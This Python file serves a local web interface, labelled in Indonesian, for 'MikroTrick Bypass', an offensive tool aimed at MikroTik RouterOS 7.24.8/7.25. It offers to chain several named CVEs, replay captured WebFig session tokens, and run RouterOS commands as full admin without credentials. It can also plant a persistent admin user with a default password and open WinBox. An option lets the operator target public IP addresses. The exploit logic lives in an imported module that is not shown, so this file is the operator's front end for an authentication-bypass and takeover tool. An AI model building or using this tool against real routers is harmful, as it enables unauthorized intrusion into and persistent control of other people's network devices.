"""Local web GUI fallback for Termux / machines without PyQt6."""
from __future__ import annotations

import json
import shutil
import subprocess
import sys
import threading
import webbrowser
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

TOOLS_DIR = Path(__file__).resolve().parent
if str(TOOLS_DIR) not in sys.path:
    sys.path.insert(0, str(TOOLS_DIR))

from mikrotrick_runner import run_action  # noqa: E402

_RUN_LOCK = threading.Lock()

HTML = r"""<!doctype html>
<html lang="id">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>MikroTrick Bypass</title>
<style>
  :root { color-scheme: dark; --bg:#07101c; --card:rgba(11,23,38,.94); --line:#1a3048; --txt:#dce8f5; --muted:#819ab1; --cyan:#22d3ee; --green:#34d399; --red:#fb7185; --yellow:#fbbf24; }
  * { box-sizing: border-box; }
  body { margin:0; font-family: ui-sans-serif, system-ui, -apple-system, "Segoe UI", Roboto, Arial, sans-serif;
    background: radial-gradient(900px 500px at 15% 0%, #0e2437 0%, transparent 60%), linear-gradient(135deg, #07101c, #050b12 65%);
    color: var(--txt); min-height: 100vh; padding: 18px; }
  .wrap { max-width: 1180px; margin: 0 auto; }
  header { display:flex; align-items:center; gap:12px; margin: 4px 2px 16px; }
  .mark { width:44px; height:44px; border-radius:12px; display:grid; place-items:center; font-weight:900; color:#04110b;
    background: linear-gradient(135deg, #22c55e, #06b6d4); font-size:18px; }
  h1 { margin:0; font-size:23px; letter-spacing:-.3px; }
  .sub { color:var(--muted); font-size:11px; font-weight:600; margin-top:2px; }
  .pill { margin-left:auto; font-size:11px; font-weight:800; padding:6px 12px; border-radius:99px; background:#102033; border:1px solid #1d3550; color:#8fb2cc; }
  .pill.busy { background:#2d2715; color:var(--yellow); border-color:#5b4a20; }
  .pill.ok { background:#062f24; color:var(--green); border-color:#0f5c48; }
  .pill.bad { background:#35131a; color:var(--red); border-color:#6b2432; }
  .card { background:var(--card); border:1px solid var(--line); border-radius:15px; padding:14px 16px; }
  .target { display:grid; grid-template-columns: 3fr 1fr 1fr 1fr 1fr auto; gap:10px; align-items:end; }
  .layout { display:grid; grid-template-columns: 420px 1fr; gap:14px; margin-top:14px; align-items:start; }
  .col { display:grid; gap:14px; }
  h2 { margin:0 0 4px; font-size:14px; font-weight:800; }
  .hint { color:var(--muted); font-size:11px; line-height:1.45; margin: 2px 0 9px; }
  label { display:block; color:#8ca6be; font-size:10px; font-weight:800; letter-spacing:.4px; margin-bottom:4px; }
  input[type=text], input[type=number], input[type=password] { width:100%; background:#071421; border:1px solid #223d57; color:#e6f1fb;
    border-radius:9px; padding:8px 10px; font: inherit; font-size:13px; outline:none; }
  input:focus { border-color:var(--cyan); background:#081827; }
  .row { display:flex; gap:8px; flex-wrap:wrap; align-items:center; }
  button { background:#0e2134; color:#cfe1f2; border:1px solid #25445f; border-radius:9px; padding:8px 12px; font:inherit;
    font-size:12px; font-weight:700; cursor:pointer; }
  button:hover { background:#132b43; border-color:#356287; color:#fff; }
  button:disabled { opacity:.45; cursor:wait; }
  button.primary { background:linear-gradient(135deg,#16a36a,#0891b2); border-color:#22d3a5; color:#f4fffd; font-weight:800; }
  button.danger { background:#2b1018; color:#fda4af; border-color:#5a2230; }
  .check { display:flex; align-items:center; gap:6px; color:#9db4ca; font-size:11px; margin:2px 0; }
  .check input { accent-color:#18a878; }
  .note { font-size:10px; font-weight:600; line-height:1.45; margin-top:8px; }
  .safe { color:#5fd3a6; } .write { color:var(--yellow); }
  .logcard { background:rgba(4,11,19,.96); border:1px solid #1b3a50; border-radius:15px; padding:14px 16px; min-height:540px; display:flex; flex-direction:column; }
  .loghead { display:flex; align-items:center; gap:8px; margin-bottom:8px; }
  .loghead strong { color:#bfe8df; font-size:12px; letter-spacing:1.2px; }
  .loghead .spacer { flex:1; }
  pre { margin:0; flex:1; overflow:auto; font: 11.5px/1.5 "Fira Code", "JetBrains Mono", Consolas, monospace;
    white-space:pre-wrap; word-break:break-word; color:#d7e6f4; }
  .l-ok { color:var(--green); } .l-bad { color:var(--red); } .l-warn { color:var(--yellow); } .l-info { color:#93c5fd; } .l-head { color:#a5f3fc; }
  .grid2 { display:grid; grid-template-columns: 1fr 1fr; gap:8px; }
  @media (max-width: 920px) { .layout { grid-template-columns: 1fr; } .target { grid-template-columns: 1fr 1fr 1fr; } .target .host { grid-column: 1 / -1; } .logcard { min-height:320px; } }
  @media (max-width: 520px) { body { padding:10px; } .target { grid-template-columns: 1fr 1fr; } .grid2 { grid-template-columns: 1fr; } }
</style>
</head>
<body>
<div class="wrap">
  <header>
    <div class="mark">MT</div>
    <div><h1>MikroTrick Bypass</h1><div class="sub">RouterOS 7.24.8 / 7.25 • CVE-2026-67279 + CVE-2026-86060 • CVE-2026-89035 token replay</div></div>
    <div id="status" class="pill">READY</div>
  </header>

  <section class="card">
    <div class="target">
      <div class="host"><label>TARGET HOST</label><input id="host" type="text" value="192.168.1.5"></div>
      <div><label>SSH</label><input id="ssh_port" type="number" value="22" min="1" max="65535"></div>
      <div><label>WEBFIG</label><input id="webfig_port" type="number" value="80" min="1" max="65535"></div>
      <div><label>WINBOX</label><input id="winbox_port" type="number" value="8291" min="1" max="65535"></div>
      <div><label>TIMEOUT</label><input id="timeout" type="number" value="12" min="1" max="120" step="0.5"></div>
      <div><label class="check" style="margin-bottom:8px"><input id="allow_public" type="checkbox"> IP publik</label></div>
    </div>
  </section>

  <div class="layout">
    <div class="col">
      <section class="card">
        <h2>1 · Audit pre-auth</h2>
        <div class="hint">Cek CVE SSH dan attack surface WebFig tanpa kredensial.</div>
        <div class="row">
          <button class="primary" data-action="detect">Detect</button>
          <button data-action="report">Report</button>
          <button data-action="webfig">WebFig</button>
        </div>
        <div class="note safe">● detect / report / webfig = read-only, tidak mengubah config router</div>
      </section>

      <section class="card">
        <h2>2 · WebFig token replay</h2>
        <div class="hint">CVE-2026-89035 — replay token <code>s2d</code> lintas sesi ECDH baru. Masih hidup di RouterOS 7.24.8 / 7.25 (advisory klaim fix 7.24.6).</div>
        <label>TOKEN s2d (OPSIONAL)</label>
        <input id="webfig_token" type="text" placeholder="kosongkan untuk capture via password di bawah">
        <div class="grid2" style="margin-top:8px">
          <div><label>CAPTURE USER</label><input id="webfig_user" type="text" value="admin"></div>
          <div><label>CAPTURE PASSWORD</label><input id="webfig_pass" type="text" placeholder="hanya dipakai untuk capture token"></div>
        </div>
        <div style="margin-top:8px">
          <label class="check"><input id="webfig_plant" type="checkbox"> Plant user full-admin (USER/PASSWORD kartu 4)</label>
          <label class="check"><input id="webfig_cleanup" type="checkbox"> Cleanup setelah plant</label>
          <label class="check"><input id="webfig_winbox" type="checkbox" checked> Verifikasi login WinBox</label>
          <label class="check"><input id="webfig_cleanup_after" type="checkbox"> Cleanup setelah WinBox ditutup</label>
        </div>
        <div class="row" style="margin-top:9px">
          <button class="primary" data-action="webfig-replay">Replay token</button>
          <button data-action="webfig-cleanup">Cleanup token</button>
          <button data-action="webfig-open">Replay + open WinBox</button>
        </div>
        <div class="note write">Replay read-only tanpa plant tidak menulis config. Plant / cleanup / open menulis config router.</div>
      </section>

      <section class="card">
        <h2>3 · Jalankan command</h2>
        <div class="hint">Masuk sebagai full-admin tanpa username/password.</div>
        <label>ROUTEROS COMMAND</label>
        <input id="command" type="text" value="/system identity print">
        <div class="row" style="margin-top:9px"><button class="primary" style="flex:1" data-action="exec">Run sebagai admin</button></div>
        <div class="note write">Perintah write seperti /user add atau /user set akan mengubah config router.</div>
      </section>

      <section class="card">
        <h2>4 · User &amp; WinBox</h2>
        <div class="hint">Plant user full-admin sementara atau langsung buka WinBox.</div>
        <div class="grid2">
          <div><label>USERNAME</label><input id="user" type="text" value="bypass"></div>
          <div><label>PASSWORD</label><input id="password" type="text" value="bypass"></div>
        </div>
        <div style="margin-top:8px">
          <label class="check"><input id="plant_winbox" type="checkbox" checked> Verifikasi WinBox saat plant</label>
          <label class="check"><input id="plant_cleanup" type="checkbox"> Cleanup setelah plant</label>
          <label class="check"><input id="open_cleanup_after" type="checkbox"> Cleanup setelah WinBox ditutup</label>
        </div>
        <div class="row" style="margin-top:9px">
          <button data-action="plant">Plant user</button>
          <button class="danger" data-action="cleanup">Cleanup</button>
          <button class="primary" data-action="open">Open WinBox</button>
        </div>
        <div style="margin-top:9px"><label>WINBOX BINARY (OPSIONAL)</label><input id="winbox_bin" type="text" placeholder="auto-detect"></div>
        <div class="note write">Plant / cleanup / open menulis config router. Cleanup hanya menghapus user, tidak restore password lama.</div>
      </section>
    </div>

    <section class="logcard">
      <div class="loghead"><strong>OUTPUT</strong><span class="spacer"></span><button id="clear">Clear</button></div>
      <pre id="log">[*] MikroTrick Web GUI siap. Isi target lalu pilih aksi.
[*] Chain lama: CVE-2026-67279 + CVE-2026-86060. Hidden CVE: CVE-2026-89035 WebFig token replay.
[!] Plant / cleanup / open / exec write dapat mengubah config router.</pre>
    </section>
  </div>
</div>
<script>
const $ = id => document.getElementById(id);
const statusEl = $('status'), logEl = $('log');
let busy = false;

function common() {
  return {
    host: $('host').value.trim(), ssh_port: +$('ssh_port').value, webfig_port: +$('webfig_port').value,
    winbox_port: +$('winbox_port').value, timeout: +$('timeout').value, allow_public: $('allow_public').checked
  };
}
function payload(action) {
  const p = common();
  if (action === 'exec') p.command = $('command').value;
  if (['plant','cleanup','open'].includes(action)) { p.user = $('user').value; p.password = $('password').value; }
  if (action === 'plant') { p.winbox = $('plant_winbox').checked; p.cleanup = $('plant_cleanup').checked; }
  if (action === 'open') { p.winbox_bin = $('winbox_bin').value; p.cleanup_after = $('open_cleanup_after').checked; }
  if (['webfig-replay','webfig-cleanup','webfig-open'].includes(action)) {
    p.token = $('webfig_token').value;
    p.webfig_user = $('webfig_user').value;
    p.webfig_password = $('webfig_pass').value;
    p.plant = $('webfig_plant').checked;
    p.cleanup = $('webfig_cleanup').checked;
    p.winbox = $('webfig_winbox').checked;
    p.cleanup_after = $('webfig_cleanup_after').checked;
    p.user = $('user').value;
    p.password = $('password').value;
    p.winbox_bin = $('winbox_bin').value;
  }
  return p;
}
function esc(s) { return s.replace(/[&<>]/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;'}[c])); }
function appendLog(text) {
  const lines = String(text ?? '').split('\n');
  const html = lines.map(line => {
    let cls = '';
    if (line.startsWith('[+]')) cls = 'l-ok';
    else if (line.startsWith('[!]')) cls = 'l-bad';
    else if (line.startsWith('[-]')) cls = 'l-warn';
    else if (line.startsWith('[*]')) cls = 'l-info';
    else if (line.startsWith('[')) cls = 'l-head';
    return `<span class="${cls}">${esc(line) || '&nbsp;'}</span>`;
  }).join('\n');
  logEl.innerHTML += (logEl.innerHTML ? '\n' : '') + html;
  logEl.scrollTop = logEl.scrollHeight;
}
function setBusy(on, text, cls) {
  busy = on;
  statusEl.textContent = text;
  statusEl.className = 'pill' + (cls ? ' ' + cls : '');
  document.querySelectorAll('[data-action]').forEach(b => b.disabled = on);
}
async function runAction(action) {
  if (busy) return;
  setBusy(true, 'RUNNING ' + action.toUpperCase() + '…', 'busy');
  appendLog('\n[*] >>> ' + action.toUpperCase() + '  target=' + $('host').value.trim());
  try {
    const r = await fetch('/api/run', { method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({action, ...payload(action)}) });
    const d = await r.json();
    appendLog(d.log || '');
    if (d.code === 0) { setBusy(false, 'ACTION OK', 'ok'); appendLog('[+] Selesai — exit 0'); }
    else { setBusy(false, 'EXIT ' + d.code, 'bad'); appendLog('[-] Selesai — exit ' + d.code); }
  } catch (e) {
    setBusy(false, 'ERROR', 'bad');
    appendLog('[!] ' + e);
  }
}
document.querySelectorAll('[data-action]').forEach(b => b.addEventListener('click', () => runAction(b.dataset.action)));
$('clear').addEventListener('click', () => { logEl.textContent = ''; appendLog('[*] Log dibersihkan.'); });
</script>
</body>
</html>
"""


def _open_browser(url: str) -> None:
    try:
        termux_open = shutil.which("termux-open-url")
        if termux_open:
            subprocess.Popen([termux_open, url], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            return
        webbrowser.open(url)
    except Exception:  # noqa: BLE001
        pass


def run_web(port: int = 8765, open_browser: bool = True) -> int:
    class Handler(BaseHTTPRequestHandler):
        def log_message(self, fmt, *args):  # noqa: D401
            return

        def _send(self, code: int, ctype: str, body: bytes) -> None:
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "no-store")
            self.end_headers()
            try:
                self.wfile.write(body)
            except BrokenPipeError:
                pass

        def do_GET(self):  # noqa: N802
            if self.path in ("/", "/index.html"):
                self._send(200, "text/html; charset=utf-8", HTML.encode("utf-8"))
            else:
                self._send(404, "text/plain; charset=utf-8", b"not found")

        def do_POST(self):  # noqa: N802
            if self.path != "/api/run":
                self._send(404, "application/json", b'{"code":1,"log":"not found"}')
                return
            try:
                length = int(self.headers.get("Content-Length") or 0)
                raw = self.rfile.read(length) if length else b"{}"
                data = json.loads(raw.decode("utf-8"))
                logs: list[str] = []
                with _RUN_LOCK:
                    code = run_action(str(data.get("action", "")), data, lambda text: logs.append(str(text)))
                body = json.dumps({"code": code, "log": "\n".join(logs)}).encode("utf-8")
            except Exception as exc:  # noqa: BLE001
                body = json.dumps({"code": 1, "log": f"[!] {type(exc).__name__}: {exc}"}).encode("utf-8")
            self._send(200, "application/json; charset=utf-8", body)

    server = None
    chosen_port = port
    for candidate in range(port, port + 10):
        try:
            server = ThreadingHTTPServer(("127.0.0.1", candidate), Handler)
            chosen_port = candidate
            break
        except OSError:
            continue
    if server is None:
        print(f"[!] Tidak bisa bind port {port}-{port + 9}", file=sys.stderr)
        return 1

    url = f"http://127.0.0.1:{chosen_port}/"
    print(f"[*] MikroTrick Web GUI: {url}")
    print("[*] Tekan Ctrl+C untuk berhenti.")
    if open_browser:
        threading.Thread(target=_open_browser, args=(url,), daemon=True).start()
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[*] Berhenti.")
    finally:
        server.server_close()
    return 0


if __name__ == "__main__":
    import argparse

    ap = argparse.ArgumentParser(description="MikroTrick Web GUI (fallback Termux)")
    ap.add_argument("--port", type=int, default=8765)
    ap.add_argument("--no-open", action="store_true")
    ns = ap.parse_args()
    raise SystemExit(run_web(ns.port, not ns.no_open))
